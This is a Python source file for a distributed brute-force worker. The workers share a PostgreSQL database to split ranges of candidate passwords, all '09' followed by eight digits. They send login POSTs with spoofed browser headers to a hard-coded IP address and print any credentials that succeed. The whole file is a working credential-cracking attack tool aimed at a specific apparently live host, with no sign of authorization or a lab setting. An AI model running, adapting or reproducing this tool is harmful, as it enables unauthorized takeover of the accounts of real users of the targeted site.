#!/usr/bin/env python3
"""
Distributed API Brute Force Worker (Optimized - No Password Pool)
Generates passwords on-the-fly using ranges tracked in database.
"""

import asyncio
import aiohttp
import psycopg2
import psycopg2.pool
import argparse
import sys
from datetime import datetime
from urllib.parse import urlencode
from dataclasses import dataclass
from typing import Optional, List
import signal
import os
import socket

@dataclass
class Config:
    db_host: str
    db_port: int
    db_name: str
    db_user: str
    db_password: str
    worker_id: str
    target_url: str = "http://45.32.120.75/index.php"
    concurrent_requests: int = 50
    batch_size: int = 10000
    request_timeout: int = 10
    delay_between_requests: float = 0.1
    heartbeat_interval: int = 30

class DatabaseCoordinator:
    def __init__(self, config: Config):
        self.conn_pool = psycopg2.pool.ThreadedConnectionPool(
            1, 10,
            host=config.db_host,
            port=config.db_port,
            database=config.db_name,
            user=config.db_user,
            password=config.db_password
        )
        self.worker_id = config.worker_id

    def claim_user(self):
        """Claim a user for work. Returns (user_id, username, password_hashed) or None."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT * FROM claim_user_for_work(%s, 'api')", (self.worker_id,))
            result = cur.fetchone()
            conn.commit()
            if result and result[0]:
                return result[0], result[1], result[2]
            return None
        finally:
            self.conn_pool.putconn(conn)

    def release_user(self, user_id: int):
        """Release a user from work."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT release_user_work(%s, %s)", (user_id, self.worker_id))
            conn.commit()
        finally:
            self.conn_pool.putconn(conn)

    def update_heartbeat(self, user_id: int):
        """Update work heartbeat."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT update_work_heartbeat(%s, %s)", (user_id, self.worker_id))
            conn.commit()
        finally:
            self.conn_pool.putconn(conn)

    def get_next_range(self, user_id: int, range_size: int = 1000000):
        """Get next range of passwords to try (start, end). Returns (start_idx, end_idx) or None."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()

            # Find the highest range already attempted for this user
            cur.execute("""
                SELECT COALESCE(MAX(end_password), '0900000000')
                FROM work_ranges
                WHERE user_id = %s AND status = 'completed'
            """, (user_id,))
            last_end = cur.fetchone()[0]

            # Parse last_end to get the numeric suffix
            if last_end == '0900000000':
                start_idx = 0
            else:
                start_idx = int(last_end[2:]) + 1

            end_idx = min(start_idx + range_size - 1, 99_999_999)

            if start_idx > 99_999_999:
                return None  # All passwords tried

            # Record the work range
            cur.execute("""
                INSERT INTO work_ranges (user_id, worker_id, start_password, end_password, total_passwords)
                VALUES (%s, %s, %s, %s, %s)
            """, (user_id, self.worker_id, f"09{start_idx:08d}", f"09{end_idx:08d}", end_idx - start_idx + 1))
            conn.commit()

            return start_idx, end_idx

        finally:
            self.conn_pool.putconn(conn)

    def record_attempt(self, user_id: int, password: str, success: bool,
                      http_status: int, response_text: str):
        """Record a password attempt."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT record_attempt(%s, %s, %s, 'api', %s, %s, %s)",
                       (user_id, password, self.worker_id, success, http_status, response_text[:1000]))
            result = cur.fetchone()[0]
            conn.commit()
            return result
        finally:
            self.conn_pool.putconn(conn)

    def check_if_cracked(self, user_id: int) -> bool:
        """Check if user was cracked."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT cracked FROM users WHERE id = %s", (user_id,))
            result = cur.fetchone()
            return result[0] if result else False
        finally:
            self.conn_pool.putconn(conn)

    def complete_range(self, user_id: int, start_idx: int, end_idx: int):
        """Mark a range as completed."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("""
                UPDATE work_ranges
                SET status = 'completed', completed_at = NOW()
                WHERE user_id = %s AND start_password = %s AND end_password = %s
            """, (user_id, f"09{start_idx:08d}", f"09{end_idx:08d}"))
            conn.commit()
        finally:
            self.conn_pool.putconn(conn)

class APIBruteForcer:
    def __init__(self, config: Config):
        self.config = config
        self.db = DatabaseCoordinator(config)
        self.session: Optional[aiohttp.ClientSession] = None
        self.running = True
        self.successful_cracks = 0
        self.heartbeat_task: Optional[asyncio.Task] = None

        self.headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'max-age=0',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'http://45.32.120.75',
            'Referer': 'http://45.32.120.75/index.php',
            'Upgrade-Insecure-Requests': '1',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'
        }

    async def init_session(self):
        timeout = aiohttp.ClientTimeout(total=self.config.request_timeout)
        connector = aiohttp.TCPConnector(limit=self.config.concurrent_requests * 2)
        self.session = aiohttp.ClientSession(connector=connector, timeout=timeout)

    async def close(self):
        if self.session:
            await self.session.close()
        if self.heartbeat_task:
            self.heartbeat_task.cancel()

    async def start_heartbeat(self, user_id: int):
        """Periodic heartbeat."""
        async def heartbeat_loop():
            while self.running:
                await asyncio.sleep(self.config.heartbeat_interval)
                self.db.update_heartbeat(user_id)

        self.heartbeat_task = asyncio.create_task(heartbeat_loop())

    async def attempt_login(self, username: str, password: str, user_id: int) -> bool:
        data = {
            'email_signin': username,
            'password_signin': password,
            'login': ''
        }

        try:
            async with self.session.post(
                self.config.target_url,
                headers=self.headers,
                data=urlencode(data),
                ssl=False
            ) as response:
                text = await response.text()
                success = self.check_success(text, response.status)

                is_cracked = self.db.record_attempt(user_id, password, success, response.status, text)

                if is_cracked:
                    self.successful_cracks += 1
                    print(f"[+] CRACKED: {username}:{password} (worker: {self.config.worker_id})")
                    return True

                return False

        except Exception as e:
            self.db.record_attempt(user_id, password, False, 0, str(e)[:500])
            return False

    def check_success(self, response_text: str, status_code: int) -> bool:
        error_indicators = ['Invalid', 'incorrect', 'failed', 'error', 'wrong']
        return status_code == 200 and not any(ind in response_text.lower() for ind in error_indicators)

    def generate_passwords(self, start_idx: int, end_idx: int):
        """Generate passwords in range."""
        for i in range(start_idx, end_idx + 1):
            yield f"09{i:08d}"

    async def attack_user(self, user_id: int, username: str, password_hashed: str):
        print(f"[*] Claimed user: {username} (ID: {user_id}, worker: {self.config.worker_id})")

        await self.start_heartbeat(user_id)

        try:
            while self.running:
                if self.db.check_if_cracked(user_id):
                    print(f"[+] User {username} was cracked by another worker!")
                    return

                # Get next range
                range_result = self.db.get_next_range(user_id, self.config.batch_size)
                if not range_result:
                    print(f"[-] No more password ranges for {username}")
                    break

                start_idx, end_idx = range_result
                print(f"[*] Trying passwords 09{start_idx:08d} to 09{end_idx:08d} for {username}...")

                # Process passwords in batches
                password_batch = list(self.generate_passwords(start_idx, min(start_idx + self.config.concurrent_requests - 1, end_idx)))

                for pwd in password_batch:
                    if not self.running:
                        break

                    result = await self.attempt_login(username, pwd, user_id)
                    if result:
                        self.db.complete_range(user_id, start_idx, end_idx)
                        return

                    # Update progress if we've moved past current range
                    current_idx = int(pwd[2:])
                    if current_idx >= end_idx:
                        break

                # Mark range as completed
                self.db.complete_range(user_id, start_idx, end_idx)

                await asyncio.sleep(self.config.delay_between_requests)

            print(f"[✗] Finished {username} (not cracked)")

        finally:
            if self.heartbeat_task:
                self.heartbeat_task.cancel()
                self.heartbeat_task = None

    async def run(self):
        await self.init_session()

        try:
            while self.running:
                result = self.db.claim_user()
                if not result:
                    print("[+] No more users available. All cracked or in progress.")
                    await asyncio.sleep(10)
                    continue

                user_id, username, password_hashed = result

                try:
                    await self.attack_user(user_id, username, password_hashed)
                finally:
                    self.db.release_user(user_id)

                print(f"[*] Total cracks so far: {self.successful_cracks}")

        except KeyboardInterrupt:
            print("\n[!] Shutting down gracefully...")
        finally:
            await self.close()

def signal_handler(signum, frame):
    print(f"\n[!] Received signal {signum}, shutting down...")
    sys.exit(0)

async def main():
    parser = argparse.ArgumentParser(description="Distributed API Brute Force Worker (Optimized)")
    parser.add_argument('--db-host', required=True, help='PostgreSQL host')
    parser.add_argument('--db-port', type=int, default=5432)
    parser.add_argument('--db-name', default='brute_force_db')
    parser.add_argument('--db-user', default='bf_admin')
    parser.add_argument('--db-password', required=True, help='PostgreSQL password')
    parser.add_argument('--worker-id', default=None, help='Unique worker identifier')
    parser.add_argument('--concurrent', type=int, default=50, help='Concurrent requests')
    parser.add_argument('--batch-size', type=int, default=10000, help='Password batch size')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout')

    args = parser.parse_args()

    if not args.worker_id:
        args.worker_id = f"api_worker_{socket.gethostname()}_{os.getpid()}"

    config = Config(
        db_host=args.db_host,
        db_port=args.db_port,
        db_name=args.db_name,
        db_user=args.db_user,
        db_password=args.db_password,
        worker_id=args.worker_id,
        concurrent_requests=args.concurrent,
        batch_size=args.batch_size,
        request_timeout=args.timeout
    )

    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    print(f"[*] Starting worker: {args.worker_id}")
    print(f"[*] Connecting to database: {args.db_host}:{args.db_port}/{args.db_name}")

    forcer = APIBruteForcer(config)
    await forcer.run()

if __name__ == "__main__":
    asyncio.run(main())
